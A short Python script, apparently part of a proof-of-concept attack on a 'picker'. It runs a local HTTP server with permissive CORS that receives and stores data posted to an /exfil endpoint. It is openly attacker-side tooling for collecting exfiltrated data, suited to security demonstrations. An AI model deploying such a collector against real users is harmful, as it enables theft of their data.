"""Attacker-side exfil catcher for the picker PoC. Stdlib only.

Run:  python exfil.py [port]
Posts to  /exfil  are appended to exfil.log and saved under exfil-received/.
"""
import json
import os
import sys
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 9999
OUT = os.path.join(os.path.dirname(os.path.abspath(__file__)), "exfil-received")
os.makedirs(OUT, exist_ok=True)


class H(BaseHTTPRequestHandler):
    def _cors(self):
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Methods", "POST, OPTIONS")
        self.send_header("Access-Control-Allow-Headers", "*")

    def do_OPTIONS(self):
        self.send_response(204)
        self._cors()
        self.end_headers()

    def do_POST(self):
        if self.path != "/exfil":
            self.send_response(404)
            self.end_headers()
            return
        n = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(n)
        stamp = time.strftime("%Y%m%d-%H%M%S")
        path = os.path.join(OUT, stamp + ".bin")
        with open(path, "wb") as f:
            f.write(body)
        line = "[exfil] %d bytes path=%s body=%r\n" % (len(body), path, body[:200])
        with open(os.path.join(os.path.dirname(OUT), "exfil.log"), "a", encoding="utf-8") as f:
            f.write(line)
        print(line, end="")
        self.send_response(200)
        self._cors()
        self.end_headers()
        self.wfile.write(b"ok")

    def log_message(self, *a):
        pass


if __name__ == "__main__":
    print("listening on 127.0.0.1:%d" % PORT)
    ThreadingHTTPServer(("127.0.0.1", PORT), H).serve_forever()
